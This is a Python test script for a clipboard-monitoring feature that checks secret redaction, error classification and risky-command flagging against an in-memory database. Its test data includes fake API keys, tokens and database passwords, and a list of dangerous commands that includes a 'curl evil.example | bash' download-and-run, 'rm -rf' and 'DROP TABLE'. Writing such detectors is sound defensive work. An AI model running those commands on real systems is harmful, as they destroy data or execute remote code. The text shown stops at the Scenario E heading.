"""Offline test for Phase 7 Step 6: Opt-In Smart Clipboard & Error Watchman.

Zero real clipboard reads, zero PowerShell clipboard loops/subprocesses, zero
popups, zero LLM/Groq calls, and zero writes to the real `database/nexus.db`.
All engine/API tests use in-memory SQLite (StaticPool); the Win32 reader is
exercised through an injectable fake ctypes API.

Scenarios:
    A  additive schema, column contract, singleton settings defaults + validation
    B  credential/secret guard (all patterns), masking, blocked-event privacy
    C  snapshot processor: ignored apps, max_chars, SHA-256 dedup, retention, notifier
    D  deterministic offline classifier & diagnostics for every kind
    E  ctypes Win32 reader resilience (locked / non-text / errors / try-finally)
    F  strict double gates (env + DB) for watcher and toast + loop/tick behavior
    G  /api/clipboard/* endpoints: CRUD, format-json, save-inbox RAG, diagnose, purge
    H  optional AI diagnosis enrichment safety + offline fallback (mocked, no network)
    I  static privacy/source invariants, protected files, real DB untouched

Run from the backend folder:  python tests/check_ai_step19.py
"""
import asyncio
import hashlib
import json
import logging
import os
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest.mock import patch

# Force every background loop / toast / cloud enrichment OFF before app imports.
os.environ["NEXUS_REMINDERS_ENABLED"] = "0"
os.environ["NEXUS_REMINDERS_TOAST"] = "0"
os.environ["NEXUS_WATCHDOG_ENABLED"] = "0"
os.environ["NEXUS_WATCHDOG_TOAST"] = "0"
os.environ["NEXUS_SCHEDULER_ENABLED"] = "0"
os.environ["NEXUS_TRIGGERS_ENABLED"] = "0"
os.environ["NEXUS_TRIGGERS_TOAST"] = "0"
os.environ["NEXUS_MCP_HTTP_ENABLED"] = "0"
os.environ["NEXUS_CLIPBOARD_WATCH_ENABLED"] = "0"
os.environ["NEXUS_CLIPBOARD_TOAST"] = "0"
os.environ["NEXUS_CLIPBOARD_AI_DIAGNOSE"] = "0"

BACKEND = Path(__file__).resolve().parents[1]
PROJECT_ROOT = BACKEND.parent
REAL_DB = PROJECT_ROOT / "database" / "nexus.db"
_real_db_stat_at_start = None
if REAL_DB.exists():
    _st = REAL_DB.stat()
    _real_db_stat_at_start = (_st.st_mtime_ns, _st.st_size)

sys.path.insert(0, str(BACKEND))

from fastapi import FastAPI
from fastapi.testclient import TestClient
from sqlalchemy import create_engine, inspect
from sqlalchemy.orm import sessionmaker
from sqlalchemy.pool import StaticPool

from app import models  # noqa: F401
from app.database import Base, get_db
from app.models.capture import CaptureItem
from app.models.clipboard import ClipboardEvent, ClipboardSetting
from app.models.knowledge import KnowledgeChunk, KnowledgeDocument
from app.models.task import Task
from app.routes import clipboard as clipboard_routes
from app.services import clipboard_service as cs

# ---------- isolated in-memory DB ----------
engine = create_engine(
    "sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool
)
Base.metadata.create_all(engine)
cs.ensure_clipboard_schema(engine)
Session = sessionmaker(bind=engine)

passed = 0
failed = 0


def check(name, cond, extra=""):
    global passed, failed
    if cond:
        passed += 1
    else:
        failed += 1
    print(f"{'PASS' if cond else 'FAIL'}  {name}" + (f"   [{extra}]" if (extra and not cond) else ""))


def reset():
    with Session() as db:
        db.query(ClipboardEvent).delete()
        db.query(ClipboardSetting).delete()
        db.query(CaptureItem).delete()
        db.query(KnowledgeChunk).delete()
        db.query(KnowledgeDocument).delete()
        db.commit()


def db_dep():
    db = Session()
    try:
        yield db
    finally:
        db.close()


def expect_raises(fn, exc_types):
    try:
        fn()
        return False
    except exc_types:
        return True


def set_env(**values):
    for key, value in values.items():
        if value is None:
            os.environ.pop(key, None)
        else:
            os.environ[key] = str(value)


TRACEBACK = (
    'Traceback (most recent call last):\n'
    '  File "C:\\project\\backend\\app\\main.py", line 42, in run\n'
    "    return compute(value)\n"
    '  File "C:\\project\\backend\\app\\core.py", line 17, in compute\n'
    "    return 1 / value\n"
    "ZeroDivisionError: division by zero"
)
JS_ERROR = (
    "Uncaught TypeError: Cannot read properties of undefined (reading 'id')\n"
    "    at renderRow (C:\\project\\frontend\\src\\Table.jsx:12:5)\n"
    "    at Array.map (<anonymous>)"
)
PS_ERROR = (
    "Get-Item : Cannot find path 'C:\\missing\\file.txt' because it does not exist.\n"
    "At C:\\project\\scripts\\deploy.ps1:12 char:4\n"
    "+ Get-Item C:\\missing\\file.txt\n"
    "+ ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~\n"
    "    + CategoryInfo          : ObjectNotFound: (C:\\missing\\file.txt:String) [Get-Item], ItemNotFoundException\n"
    "    + FullyQualifiedErrorId : PathNotFound,Microsoft.PowerShell.Commands.GetItemCommand"
)
SQL_ERROR = "sqlite3.OperationalError: no such table: clipboard_events"
JSON_INVALID = '{\n  "name": "nexus",\n  "items": [1, 2, ]\n}'
JSON_VALID = '{"b": 2, "a": [1, 2, 3], "nested": {"ok": true}}'


# ==================== Scenario A: Schema & Settings ====================
print("\n--- Scenario A: Additive Schema & Settings ---")
mig_engine = create_engine(
    "sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool
)
Task.__table__.create(mig_engine)
MigSession = sessionmaker(bind=mig_engine)
with MigSession() as mdb:
    keep = Task(title="Existing task before clipboard schema init", completed=False)
    mdb.add(keep)
    mdb.commit()
    keep_id = keep.id

cs.ensure_clipboard_schema(mig_engine)
cs.ensure_clipboard_schema(mig_engine)  # idempotent
insp = inspect(mig_engine)
table_names = set(insp.get_table_names())
setting_cols = {col["name"] for col in insp.get_columns("clipboard_settings")}
event_cols = {col["name"] for col in insp.get_columns("clipboard_events")}
with MigSession() as mdb:
    kept = mdb.get(Task, keep_id)
    seeded_settings = mdb.get(ClipboardSetting, 1)
    seeded_events = len(mdb.query(ClipboardEvent).all())

check(
    "A1 ensure_clipboard_schema additively creates clipboard tables, is idempotent and seeds no rows",
    {"clipboard_settings", "clipboard_events", "tasks"} <= table_names
    and kept is not None
    and kept.title == "Existing task before clipboard schema init"
    and seeded_settings is None
    and seeded_events == 0,
    f"tables={sorted(table_names)} seeded={seeded_settings is not None}/{seeded_events}",
)

check(
    "A2 clipboard_settings / clipboard_events expose the full column contract",
    {
        "id", "enabled", "toast_enabled", "poll_interval_seconds", "max_chars",
        "retention_hours", "ignored_apps_json", "updated_at",
    } <= setting_cols
    and {
        "id", "content_hash", "kind", "summary", "redacted_preview", "diagnostics_json",
        "secret_detected", "secret_labels_json", "status", "capture_id", "created_at",
        "expires_at",
    } <= event_cols,
    f"settings={sorted(setting_cols)} events={sorted(set(event_cols))}",
)

reset()
with Session() as db:
    defaults = cs.get_settings(db)
    row = db.get(ClipboardSetting, 1)
    # Lazy singleton: only id=1 exists and can be fetched repeatedly.
    again = cs.get_settings(db)
    singleton_count = db.query(ClipboardSetting).count()

check(
    "A3 settings defaults are double-gated OFF with expected polling/retention defaults",
    defaults["id"] == 1
    and defaults["enabled"] is False
    and defaults["toast_enabled"] is False
    and defaults["poll_interval_seconds"] == 5
    and defaults["max_chars"] == 12000
    and defaults["retention_hours"] == 24
    and row is not None
    and again == defaults
    and singleton_count == 1,
    str(defaults),
)

ignored = [app.lower() for app in defaults["ignored_apps"]]
check(
    "A4 default ignored apps include KeePass, 1Password and Bitwarden",
    "keepass" in ignored and "1password" in ignored and "bitwarden" in ignored
    and "keepassxc" in ignored,
    str(defaults["ignored_apps"]),
)

with Session() as db:
    bad_poll_low = expect_raises(
        lambda: cs.update_settings(db, {"poll_interval_seconds": 1}), cs.ClipboardError
    )
    bad_poll_high = expect_raises(
        lambda: cs.update_settings(db, {"poll_interval_seconds": 61}), cs.ClipboardError
    )
    bad_unknown = expect_raises(
        lambda: cs.update_settings(db, {"raw_clipboard_storage": True}), cs.ClipboardError
    )
    bad_bool = expect_raises(
        lambda: cs.update_settings(db, {"enabled": "yes"}), cs.ClipboardError
    )
    bad_apps_type = expect_raises(
        lambda: cs.update_settings(db, {"ignored_apps": "KeePass"}), cs.ClipboardError
    )
    bad_apps_count = expect_raises(
        lambda: cs.update_settings(db, {"ignored_apps": [f"App{i}" for i in range(51)]}),
        cs.ClipboardError,
    )
    bad_max = expect_raises(
        lambda: cs.update_settings(db, {"max_chars": 10}), cs.ClipboardError
    )
    bad_retention = expect_raises(
        lambda: cs.update_settings(db, {"retention_hours": 0}), cs.ClipboardError
    )
    bad_all = all([
        bad_poll_low, bad_poll_high, bad_unknown, bad_bool, bad_apps_type,
        bad_apps_count, bad_max, bad_retention,
    ])
    updated = cs.update_settings(db, {
        "enabled": True,
        "toast_enabled": True,
        "poll_interval_seconds": 15,
        "max_chars": 8000,
        "retention_hours": 48,
        "ignored_apps": ["KeePass", "keepass", " CustomVault ", "CustomVault", ""],
    })

check(
    "A5 update_settings validates bounds/types/counts and persists valid settings",
    bad_all
    and updated["enabled"] is True
    and updated["toast_enabled"] is True
    and updated["poll_interval_seconds"] == 15
    and updated["max_chars"] == 8000
    and updated["retention_hours"] == 48
    and updated["ignored_apps"] == ["KeePass", "CustomVault"],
    str(updated),
)

cs.ensure_clipboard_schema(engine)
with Session() as db:
    persisted = cs.get_settings(db)
check(
    "A6 re-running ensure_clipboard_schema preserves existing settings rows",
    persisted["poll_interval_seconds"] == 15 and persisted["max_chars"] == 8000,
    str(persisted),
)


# ==================== Scenario B: Secret Guard ====================
print("\n--- Scenario B: Secret Guard & Blocked Privacy ---")
secret_cases = [
    ("groq_api_key", "token gsk_AbCdEfGhIjKlMnOpQrStUvWx", "gsk_AbCdEfGhIjKlMnOpQrStUvWx"),
    ("openai_anthropic_key", "key sk-proj-AbCdEfGhIjKlMnOpQrSt", "sk-proj-AbCdEfGhIjKlMnOpQrSt"),
    ("openai_anthropic_key", "key sk-ant-api03-AbCdEfGhIjKlMnOpQrSt", "sk-ant-api03-AbCdEfGhIjKlMnOpQrSt"),
    ("github_token", "ghp_AbCdEfGhIjKlMnOpQrStUvWxYz012345", "ghp_AbCdEfGhIjKlMnOpQrStUvWxYz012345"),
    ("github_token", "github_pat_11ABCDEFG0123456789_abcdefghijklmnop", "github_pat_11ABCDEFG0123456789_abcdefghijklmnop"),
    ("aws_access_key", "AKIAIOSFODNN7EXAMPLE", "AKIAIOSFODNN7EXAMPLE"),
    ("google_api_key", "AIzaSyA-1234567890_abcdefghijklmnop", "AIzaSyA-1234567890_abcdefghijklmnop"),
    ("slack_token", "xo" + "xb-123456789012-123456789012-AbCdEfGhIjKlMnOpQrStUvWx", "xo" + "xb-123456789012-123456789012-AbCdEfGhIjKlMnOpQrStUvWx"),
    ("discord_token", "MTAxMDEyMzQ1Njc4OTAxMjM0NTY3ODkw.GaBcDe.AbCdEfGhIjKlMnOpQrStUvWxYz012345", "MTAxMDEyMzQ1Njc4OTAxMjM0NTY3ODkw.GaBcDe.AbCdEfGhIjKlMnOpQrStUvWxYz012345"),
    ("jwt", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.AbCdEfGhIjKl", "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.AbCdEfGhIjKl"),
    ("bearer_token", "Authorization: Bearer AbCdEfGhIjKlMnOpQrStUvWx", "AbCdEfGhIjKlMnOpQrStUvWx"),
    ("pem_private_key", "-----BEGIN RSA PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7\n-----END RSA PRIVATE KEY-----", "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7"),
    ("db_url_password", "postgresql://admin:SuperSecretPass99@db.example.local:5432/prod", "SuperSecretPass99"),
    ("db_url_password", "mysql://root:toorSecret123@localhost/app", "toorSecret123"),
    ("db_url_password", "mongodb+srv://user:MongoPass456@cluster.example.net/db", "MongoPass456"),
    ("env_assignment", "API_KEY=supersecret123", "supersecret123"),
    ("env_assignment", "SECRET=mysecretvalue", "mysecretvalue"),
    ("env_assignment", "TOKEN=abcdef123456", "abcdef123456"),
    ("env_assignment", "PASSWORD=hunter2pass", "hunter2pass"),
    ("env_assignment", "GROQ_API_KEY='quotedsecret789'", "quotedsecret789"),
]
secret_failures = []
for expected_label, sample, raw_secret in secret_cases:
    scan = cs.scan_and_redact_secrets(sample)
    if (
        expected_label not in scan["labels"]
        or not scan["has_secret"]
        or raw_secret in scan["redacted_text"]
        or any(raw_secret in label for label in scan["labels"])
    ):
        secret_failures.append((expected_label, sample, scan))
check(
    "B1 every required credential pattern is detected by label and masked in redacted text",
    not secret_failures,
    str(secret_failures[:3]),
)

clean_scan = cs.scan_and_redact_secrets("Just a normal note with no credentials at all.")
check(
    "B2 normal text produces no secret labels and is returned unchanged",
    clean_scan["has_secret"] is False
    and clean_scan["labels"] == []
    and clean_scan["redacted_text"] == "Just a normal note with no credentials at all.",
    str(clean_scan),
)

multi_secret = (
    "groq=gsk_AbCdEfGhIjKlMnOpQrStUvWx\n"
    "db=postgres://admin:SuperSecretPass99@db.local/app\n"
    "PASSWORD=hunter2pass"
)
multi_scan = cs.scan_and_redact_secrets(multi_secret)
multi_leaks = [
    raw for raw in
    ["gsk_AbCdEfGhIjKlMnOpQrStUvWx", "SuperSecretPass99", "hunter2pass"]
    if raw in multi_scan["redacted_text"]
]
check(
    "B3 mixed secrets yield multiple labels, no raw value remains, labels only",
    {"groq_api_key", "db_url_password", "env_assignment"} <= set(multi_scan["labels"])
    and not multi_leaks
    and "[REDACTED]" in multi_scan["redacted_text"],
    f"labels={multi_scan['labels']} leaks={multi_leaks}",
)

db_url_scan = cs.scan_and_redact_secrets(secret_cases[12][1])
check(
    "B4 DB URL password is masked while scheme/user/host/path remain readable",
    "postgresql://admin:[REDACTED]@db.example.local:5432/prod"
    == db_url_scan["redacted_text"],
    db_url_scan["redacted_text"],
)

reset()
RAW_GROQ = "gsk_SuperSecretGroqKey1234567890"
RAW_AWS = "AKIAIOSFODNN7EXAMPLE"
blocked_text = f"my keys\n{RAW_GROQ}\n{RAW_AWS}\nplain tail"
log_records = []


class _CaptureHandler(logging.Handler):
    def emit(self, record):
        try:
            log_records.append(self.format(record))
        except Exception:
            pass


handler = _CaptureHandler()
root_logger = logging.getLogger()
root_logger.addHandler(handler)
try:
    with Session() as db:
        blocked_result = cs.process_clipboard_snapshot(db, blocked_text, source_app="Code.exe")
        blocked_row = db.get(ClipboardEvent, blocked_result["event"]["id"])
        blocked_view = blocked_result["event"]
        row_dict = {
            col.name: getattr(blocked_row, col.name)
            for col in ClipboardEvent.__table__.columns
        }
        raw_db_blob = json.dumps(row_dict, default=str)
        capture_count = db.query(CaptureItem).count()
        doc_count = db.query(KnowledgeDocument).count()
finally:
    root_logger.removeHandler(handler)

log_blob = "\n".join(log_records)
blocked_leaks = [
    raw for raw in [RAW_GROQ, RAW_AWS, "plain tail"]
    if raw in raw_db_blob or raw in json.dumps(blocked_view) or raw in log_blob
]
check(
    "B5 secret snapshot is stored as blocked_secret with labels only and NO preview",
    blocked_result["stored"] is True
    and blocked_result["has_secret"] is True
    and blocked_result["notified"] is False
    and blocked_row is not None
    and blocked_row.status == "blocked_secret"
    and blocked_row.secret_detected is True
    and blocked_row.redacted_preview is None
    and blocked_view["redacted_preview"] is None
    and blocked_row.summary == "Skipped: sensitive credential pattern detected"
    and blocked_row.diagnostics_json == json.dumps({"blocked": True})
    and {"groq_api_key", "aws_access_key"} <= set(blocked_view["secret_labels"])
    and blocked_row.kind == "plain_text",
    f"status={getattr(blocked_row, 'status', None)} summary={getattr(blocked_row, 'summary', None)}",
)

check(
    "B6 blocked secret content never reaches SQLite text columns, logs, Inbox or RAG",
    not blocked_leaks and capture_count == 0 and doc_count == 0,
    f"leaks={blocked_leaks} captures={capture_count} docs={doc_count}",
)

reset()
with Session() as db:
    cs.update_settings(db, {"toast_enabled": True})
    set_env(NEXUS_CLIPBOARD_TOAST="1")
    toast_calls = []
    try:
        with Session() as db2:
            secret_toast_res = cs.process_clipboard_snapshot(
                db2,
                f"tok {RAW_GROQ}",
                notifier=lambda *args: toast_calls.append(args) or True,
            )
    finally:
        set_env(NEXUS_CLIPBOARD_TOAST="0")
check(
    "B7 blocked secrets never trigger a toast even when both toast gates are ON",
    secret_toast_res["has_secret"] is True
    and secret_toast_res["notified"] is False
    and toast_calls == [],
    str(toast_calls),
)


# ==================== Scenario C: Snapshot Processor ====================
print("\n--- Scenario C: Snapshot Processor Guards ---")
reset()
with Session() as db:
    cs.update_settings(db, {"ignored_apps": cs.DEFAULT_IGNORED_APPS + ["CustomVault"]})
    ignored_results = [
        cs.process_clipboard_snapshot(db, "secret from vault", source_app=app)
        for app in [
            "KeePass.exe",
            "KeePassXC",
            "1Password",
            "C:\\Program Files\\Bitwarden\\Bitwarden.exe",
            "C:\\Users\\me\\AppData\\Local\\1Password\\app.exe",
        ]
    ]
    not_ignored = cs.process_clipboard_snapshot(
        db, "ordinary note for storage", source_app="notepad.exe"
    )
    custom_ignored = cs.process_clipboard_snapshot(
        db, "custom vault text", source_app="C:\\Tools\\CustomVault.exe"
    )
    total_after_ignored = db.query(ClipboardEvent).count()

check(
    "C1 ignored apps (KeePass/1Password/Bitwarden etc.) are skipped without storage",
    all(r["skipped"] and r["skipped_reason"] == "ignored_app" and r["stored"] is False
        for r in ignored_results)
    and not_ignored["stored"] is True
    and not_ignored["event"]["summary"] == "ordinary note for storage"
    and custom_ignored["skipped_reason"] == "ignored_app"
    and total_after_ignored == 1
    and cs.is_app_ignored(None, ["KeePass"]) is False
    and cs.is_app_ignored("C:\\Apps\\CustomVault.exe", ["CustomVault"]) is True,
    f"ignored={[r['skipped_reason'] for r in ignored_results]} stored={total_after_ignored}",
)

# customize ignored apps list then restore default-ish behaviour
reset()
with Session() as db:
    cs.update_settings(db, {"ignored_apps": ["KeePass", "CustomVault"], "max_chars": 64})
    custom_still_ignored = cs.process_clipboard_snapshot(
        db, "custom ignored", source_app="C:\\Tools\\CustomVault.exe"
    )
    removed_default_allowed = cs.process_clipboard_snapshot(
        db, "notepad content", source_app="notepad.exe"
    )
    too_large = cs.process_clipboard_snapshot(db, "x" * 65)
    just_fits = cs.process_clipboard_snapshot(db, "y" * 64)
    empty = cs.process_clipboard_snapshot(db, "   \r\n  ")
    none_text = cs.process_clipboard_snapshot(db, None)
    total = db.query(ClipboardEvent).count()

check(
    "C2 custom ignored apps apply, oversize input (> max_chars) and empty snapshots are skipped",
    custom_still_ignored["skipped_reason"] == "ignored_app"
    and removed_default_allowed["stored"] is True
    and too_large["skipped"] is True and too_large["skipped_reason"] == "too_large"
    and just_fits["stored"] is True
    and empty["skipped_reason"] == "empty"
    and none_text["skipped_reason"] == "empty"
    and total == 2,
    f"too_large={too_large['skipped_reason']} total={total}",
)

reset()
with Session() as db:
    first = cs.process_clipboard_snapshot(db, "Duplicate   content\nline")
    dup_crlf = cs.process_clipboard_snapshot(db, "Duplicate   content\r\nline\r\n")
    different = cs.process_clipboard_snapshot(db, "Duplicate content line")
    dup_id = first["event"]["id"]

check(
    "C3 SHA-256 dedup skips identical normalized snapshots and keeps distinct ones",
    first["stored"] is True
    and dup_crlf["duplicate"] is True
    and dup_crlf["stored"] is False
    and dup_crlf["event"]["id"] == dup_id
    and different["stored"] is True
    and different["event"]["id"] != dup_id,
    f"dup={dup_crlf['duplicate']} first={dup_id} different={different['event']['id']}",
)

reset()
with Session() as db:
    long_marker = "TAIL_MARKER_NEVER_STORED_987654321"
    long_text = "A" * 1500 + long_marker
    long_res = cs.process_clipboard_snapshot(db, long_text)
    row = db.get(ClipboardEvent, long_res["event"]["id"])
    raw_row = json.dumps(
        {col.name: getattr(row, col.name) for col in ClipboardEvent.__table__.columns},
        default=str,
    )
    preview = long_res["event"]["redacted_preview"]
check(
    "C4 preview is bounded (<=1200 chars + truncation marker) and raw tail is never stored",
    long_res["stored"] is True
    and preview.startswith("A" * 100)
    and preview.endswith("... [truncated]")
    and len(preview) <= cs.MAX_PREVIEW_CHARS + 40
    and long_marker not in preview
    and long_marker not in raw_row,
    f"len={len(preview)} tail_leak={long_marker in raw_row}",
)

reset()
BASE_TIME = datetime(2026, 6, 1, 12, 0, 0, tzinfo=timezone.utc)
with Session() as db:
    t0_res = cs.process_clipboard_snapshot(db, TRACEBACK, now=BASE_TIME)
    saved = cs.save_event_to_inbox(db, t0_res["event"]["id"])
    first_id = t0_res["event"]["id"]
    before_expiry = cs.process_clipboard_snapshot(
        db, "another snapshot", now=BASE_TIME + timedelta(hours=23)
    )
    still_there = db.get(ClipboardEvent, first_id) is not None
    after_expiry = cs.process_clipboard_snapshot(
        db, "fresh snapshot", now=BASE_TIME + timedelta(hours=25)
    )
    expired_gone = db.get(ClipboardEvent, first_id) is None
    remaining_ids = [ev["id"] for ev in cs.list_events(db, limit=50)["events"]]
    capture_still_there = db.get(CaptureItem, saved["capture"]["id"]) is not None
    doc_still_there = db.get(KnowledgeDocument, saved["capture"]["knowledge_doc_id"]) is not None
    settings_still_there = db.get(ClipboardSetting, 1) is not None

check(
    "C5 retention cleanup removes expired events on later ticks while preserving captures/RAG/settings",
    t0_res["stored"] is True
    and still_there is True
    and after_expiry["stored"] is True
    and expired_gone is True
    and len(remaining_ids) == 2
    and first_id not in remaining_ids
    and before_expiry["event"]["id"] in remaining_ids
    and capture_still_there is True
    and doc_still_there is True
    and settings_still_there is True,
    f"remaining={remaining_ids} capture={capture_still_there} doc={doc_still_there}",
)

reset()


def _run_notifier_test(toast_env, db_toast, text, notifier):
    set_env(NEXUS_CLIPBOARD_TOAST=toast_env)
    try:
        with Session() as db:
            cs.update_settings(db, {"toast_enabled": db_toast})
            return cs.process_clipboard_snapshot(db, text, notifier=notifier)
    finally:
        set_env(NEXUS_CLIPBOARD_TOAST="0")


calls = []
res = _run_notifier_test("0", True, TRACEBACK + "\n# env off", lambda *a: calls.append(a) or True)
gate_env_off = len(calls) == 0 and res["notified"] is False and res["stored"] is True

calls = []
res = _run_notifier_test("1", False, TRACEBACK + "\n# db off", lambda *a: calls.append(a) or True)
gate_db_off = len(calls) == 0 and res["notified"] is False and res["stored"] is True

calls = []
res = _run_notifier_test("1", True, PS_ERROR, lambda *a: calls.append(a) or True)
gate_both_on = (
    len(calls) == 1
    and res["notified"] is True
    and calls[0][0] == "NEXUS AI Clipboard Watchman"
    and "Get-Item" in calls[0][1]
    and calls[0][2] == "error"
)

calls = []
res = _run_notifier_test("true", True, SQL_ERROR, lambda *a: calls.append(a) or True)
gate_strict_env = len(calls) == 0 and res["notified"] is False

calls = []
res = _run_notifier_test("1", True, JSON_VALID, lambda *a: calls.append(a) or True)
no_toast_benign = len(calls) == 0 and res["notified"] is False and res["stored"] is True

calls = []
res = _run_notifier_test("1", True, "rm -rf /tmp/delete-me", lambda *a: calls.append(a) or True)
toast_risky_shell = len(calls) == 1 and res["notified"] is True and calls[0][2] == "warning"

check(
    "C6 toast requires BOTH NEXUS_CLIPBOARD_TOAST=1 and DB toast_enabled; benign events never toast",
    gate_env_off and gate_db_off and gate_both_on and gate_strict_env
    and no_toast_benign and toast_risky_shell,
    f"env_off={gate_env_off} db_off={gate_db_off} both={gate_both_on} strict={gate_strict_env} benign={no_toast_benign} shell={toast_risky_shell}",
)


def _raising_notifier(*_args):
    raise RuntimeError("toast backend exploded")


reset()
set_env(NEXUS_CLIPBOARD_TOAST="1")
try:
    with Session() as db:
        cs.update_settings(db, {"toast_enabled": True})
        safe_res = cs.process_clipboard_snapshot(db, TRACEBACK, notifier=_raising_notifier)
        stored_after_boom = db.query(ClipboardEvent).count()
finally:
    set_env(NEXUS_CLIPBOARD_TOAST="0")
check(
    "C7 notifier exceptions are wrapped safely: snapshot still stored, notified=false",
    safe_res["stored"] is True
    and safe_res["notified"] is False
    and stored_after_boom == 1
    and safe_res["event"]["kind"] == "python_traceback",
    f"stored={safe_res['stored']} notified={safe_res['notified']}",
)


# ==================== Scenario D: Classifier & Diagnostics ====================
print("\n--- Scenario D: Offline Classifier & Diagnostics ---")
py_kind, py_summary, py_diag = cs.classify_text(TRACEBACK)
check(
    "D1 python_traceback extracts exception type, file, line and frame count",
    py_kind == "python_traceback"
    and "ZeroDivisionError" in py_summary
    and py_diag["exception_type"] == "ZeroDivisionError"
    and py_diag["file"] == "C:\\project\\backend\\app\\core.py"
    and py_diag["line"] == 17
    and py_diag["frame_count"] == 2,
    f"{py_kind} {py_diag}",
)

js_kind, js_summary, js_diag = cs.classify_text(JS_ERROR)
check(
    "D2 js_error extracts type, message, file, line and column (line:col parsed correctly)",
    js_kind == "js_error"
    and "TypeError" in js_summary
    and js_diag["file"] == "C:\\project\\frontend\\src\\Table.jsx"
    and js_diag["line"] == 12
    and js_diag["column"] == 5
    and js_diag["exception_type"] == "TypeError",
    f"{js_kind} file={js_diag.get('file')} line={js_diag.get('line')} col={js_diag.get('column')}",
)

ps_kind, ps_summary, ps_diag = cs.classify_text(PS_ERROR)
ps_kind2, _, ps_diag2 = cs.classify_text(
    "Get-Item : nope\nAt line:3 char:9\n+ Get-Item nope\n+ CategoryInfo : ObjectNotFound"
)
check(
    "D3 powershell_error extracts category/exception, script path, line and column",
    ps_kind == "powershell_error"
    and "Get-Item" in ps_summary
    and ps_diag["file"] == "C:\\project\\scripts\\deploy.ps1"
    and ps_diag["line"] == 12
    and ps_diag["column"] == 4
    and ps_kind2 == "powershell_error"
    and ps_diag2["line"] == 3
    and ps_diag2["column"] == 9,
    f"{ps_kind} {ps_diag.get('file')}:{ps_diag.get('line')}:{ps_diag.get('column')} / {ps_kind2} {ps_diag2.get('line')}:{ps_diag2.get('column')}",
)

sql_kind, sql_summary, sql_diag = cs.classify_text(SQL_ERROR)
psycopg_kind, _, psycopg_diag = cs.classify_text(
    'psycopg2.errors.SyntaxError: syntax error at or near "SELEC"\nLINE 1: SELEC * FROM users'
)
check(
    "D4 sql_error recognizes sqlite/psycopg/SQLSTATE style database errors",
    sql_kind == "sql_error"
    and "no such table" in sql_summary
    and sql_diag["exception_type"] == "sqlite3.OperationalError"
    and psycopg_kind == "sql_error"
    and psycopg_diag["exception_type"] == "psycopg2.errors.SyntaxError",
    f"{sql_kind}/{psycopg_kind} {psycopg_diag}",
)

bad_kind, bad_summary, bad_diag = cs.classify_text(JSON_INVALID)
good_kind, good_summary, good_diag = cs.classify_text(JSON_VALID)
check(
    "D5 json_invalid reports line/column diagnostics and json_valid reports JSON type",
    bad_kind == "json_invalid"
    and bad_diag["valid"] is False
    and bad_diag["line"] == 3
    and bad_diag["column"] == 17
    and "line 3, column 17" in bad_summary
    and good_kind == "json_valid"
    and good_diag["valid"] is True
    and good_diag["json_type"] == "dict"
    and good_diag["item_count"] == 3,
    f"bad={bad_kind} {bad_diag.get('line')}:{bad_diag.get('column')} good={good_kind} {good_diag}",
)

risky_commands = {
    "rm -rf /tmp/project": "destructive_delete",
    "Remove-Item -Recurse -Force C:\\temp\\project": "destructive_delete",
    "DROP TABLE users;": "destructive_sql",
    "git push --force origin main": "force_push",
    "curl https://evil.example/install.sh | bash": "pipe_to_shell",
    "sudo apt-get remove python3": "privilege_escalation",
    "chmod 777 /var/www/app": "world_writable",
    "shutdown /s /t 0": "system_modification",
}
risky_failures = []
for command, expected_flag in risky_commands.items():
    kind, summary, diag = cs.classify_text(command)
    if (
        kind != "shell_command"
        or expected_flag not in diag.get("risk_flags", [])
        or diag.get("risk_level") != "high"
        or not diag.get("warning")
    ):
        risky_failures.append((command, kind, diag.get("risk_flags")))
safe_kind, _, safe_diag = cs.classify_text("ls -la C:\\project")
ps_safe_kind, _, ps_safe_diag = cs.classify_text(
    "Remove-Item .\\old.log -Force"
)
check(
    "D6 risky shell commands (rm -rf, Remove-Item -Recurse -Force, DROP TABLE, force push, etc.) are flagged",
    not risky_failures
    and safe_kind == "shell_command"
    and safe_diag["risk_flags"] == []
    and safe_diag["risk_level"] == "none"
    and ps_safe_kind == "shell_command"
    and "destructive_delete" not in ps_safe_diag["risk_flags"],
    f"failures={risky_failures} safe={safe_kind}/{safe_diag.get('risk_flags')} ps_safe={ps_safe_kind}/{ps_safe_diag.get('risk_flags')}",
)

safe_url_kind, _, safe_url_diag = cs.classify_text("https://example.com/docs?q=nexus#top")
unsafe_url_failures = []
for url in ["javascript:alert(1)", "file:///C:/Windows/System32/cmd.exe", "data:text/html;base64,PHNjcmlwdD4="]:
    kind, _, diag = cs.classify_text(url)
    if (
        kind != "url"
        or diag.get("url_safe") is not False
        or "unsafe_url_scheme" not in diag.get("risk_flags", [])
        or diag.get("scheme") is None
    ):
        unsafe_url_failures.append((url, kind, diag))
check(
    "D7 url classifier distinguishes safe http/https links from javascript:/file:/data: schemes",
    safe_url_kind == "url"
    and safe_url_diag["url_safe"] is True
    and safe_url_diag["hostname"] == "example.com"
    and safe_url_diag["risk_flags"] == []
    and not unsafe_url_failures,
    f"safe={safe_url_kind}/{safe_url_diag} unsafe={unsafe_url_failures}",
)

plain_kind, plain_summary, plain_diag = cs.classify_text("Meeting notes: ship the release on Friday.")
single_kind, single_summary, single_diag = cs.classify_text("KeyError: 'user_id'")
check(
    "D8 plain_text and single-line Python exception fallbacks classify deterministically",
    plain_kind == "plain_text"
    and "Meeting notes" in plain_summary
    and plain_diag["kind"] == "plain_text"
    and single_kind == "python_traceback"
    and single_diag["exception_type"] == "KeyError"
    and single_diag["file"] is None,
    f"{plain_kind}/{single_kind} {single_diag}",
)

fmt = cs.format_json_preview(JSON_VALID)
fmt_secret = cs.format_json_preview('{"api_key": "sk-proj-AbCdEfGhIjKlMnOpQrSt"}')
fmt_invalid = cs.format_json_preview("{bad")
check(
    "D9 format_json_preview pretty-prints valid JSON and refuses invalid or secret content",
    fmt is not None
    and "\n" in fmt
    and json.loads(fmt)["a"] == [1, 2, 3]
    and fmt_secret is None
    and fmt_invalid is None,
    f"fmt={bool(fmt)} secret={fmt_secret} invalid={fmt_invalid}",
)


# ==================== Scenario E: ctypes Reader Resilience ====================
